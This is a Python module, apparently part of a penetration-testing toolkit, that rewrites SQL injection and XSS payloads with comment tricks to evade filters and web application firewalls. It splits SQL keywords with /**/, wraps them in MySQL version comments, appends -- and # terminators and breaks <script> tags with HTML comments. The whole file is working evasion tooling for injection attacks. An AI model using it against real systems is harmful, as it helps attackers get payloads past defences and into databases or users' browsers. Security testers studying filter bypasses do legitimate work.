"""
Comment Injection Techniques

Author: V-8 Security Research Team
"""

import re
from typing import List


SQL_KEYWORDS = ['SELECT', 'UNION', 'FROM', 'WHERE', 'AND', 'OR', 'INSERT', 
                'UPDATE', 'DELETE', 'DROP', 'TABLE', 'ORDER', 'GROUP', 'HAVING']


def sql_inline_comment(payload: str) -> str:
    """Insert /**/ inside SQL keywords."""
    result = payload
    for kw in SQL_KEYWORDS:
        if kw.upper() in result.upper():
            idx = result.upper().find(kw.upper())
            original = result[idx:idx+len(kw)]
            mid = len(original) // 2
            replacement = original[:mid] + '/**/' + original[mid:]
            result = result[:idx] + replacement + result[idx+len(kw):]
    return result


def mysql_version_comment(payload: str) -> str:
    """Wrap keywords in MySQL version comments /*!50000 */."""
    result = payload
    for kw in SQL_KEYWORDS:
        pattern = re.compile(rf'\b{kw}\b', re.IGNORECASE)
        result = pattern.sub(f'/*!50000{kw}*/', result)
    return result


def mysql_bang_comment(payload: str) -> str:
    """Use /*!keyword*/ format."""
    result = payload
    for kw in SQL_KEYWORDS:
        pattern = re.compile(rf'\b{kw}\b', re.IGNORECASE)
        result = pattern.sub(f'/*!{kw}*/', result)
    return result


def dash_comment_end(payload: str) -> str:
    """Add -- comment at end."""
    if not payload.rstrip().endswith('--'):
        return payload + '--'
    return payload


def hash_comment_end(payload: str) -> str:
    """Add # comment at end."""
    if not payload.rstrip().endswith('#'):
        return payload + '#'
    return payload


def html_comment_inject(payload: str) -> str:
    """Insert HTML comments for XSS."""
    # Inject <!---> inside tags
    return payload.replace('<script>', '<scr<!---->ipt>')


def js_line_comment(payload: str) -> str:
    """Add JavaScript line comment."""
    return payload + '//'


def js_block_comment(payload: str) -> str:
    """Wrap in JavaScript block comment and close."""
    return '/*' + payload + '*/'


def newline_in_comment(payload: str) -> str:
    """Use newline tricks in SQL comments."""
    return payload.replace('/*', '/*%0a').replace('*/', '%0a*/')


COMMENT_TECHNIQUES = {
    'sql_inline_comment': sql_inline_comment,
    'mysql_version_comment': mysql_version_comment,
    'mysql_bang_comment': mysql_bang_comment,
    'dash_comment_end': dash_comment_end,
    'hash_comment_end': hash_comment_end,
    'html_comment_inject': html_comment_inject,
    'js_line_comment': js_line_comment,
    'js_block_comment': js_block_comment,
    'newline_in_comment': newline_in_comment,
}


def apply_comment(payload: str, technique: str) -> str:
    if technique in COMMENT_TECHNIQUES:
        return COMMENT_TECHNIQUES[technique](payload)
    return payload


def apply_all_comments(payload: str) -> List[str]:
    results = [payload]
    for name, func in COMMENT_TECHNIQUES.items():
        try:
            modified = func(payload)
            if modified != payload and modified not in results:
                results.append(modified)
        except Exception as e:  # noqa: BLE001
            pass  # Logged above or intentional skip
    return results


__all__ = ['sql_inline_comment', 'mysql_version_comment', 'mysql_bang_comment',
           'dash_comment_end', 'hash_comment_end', 'html_comment_inject',
           'js_line_comment', 'js_block_comment', 'newline_in_comment',
           'COMMENT_TECHNIQUES', 'apply_comment', 'apply_all_comments']
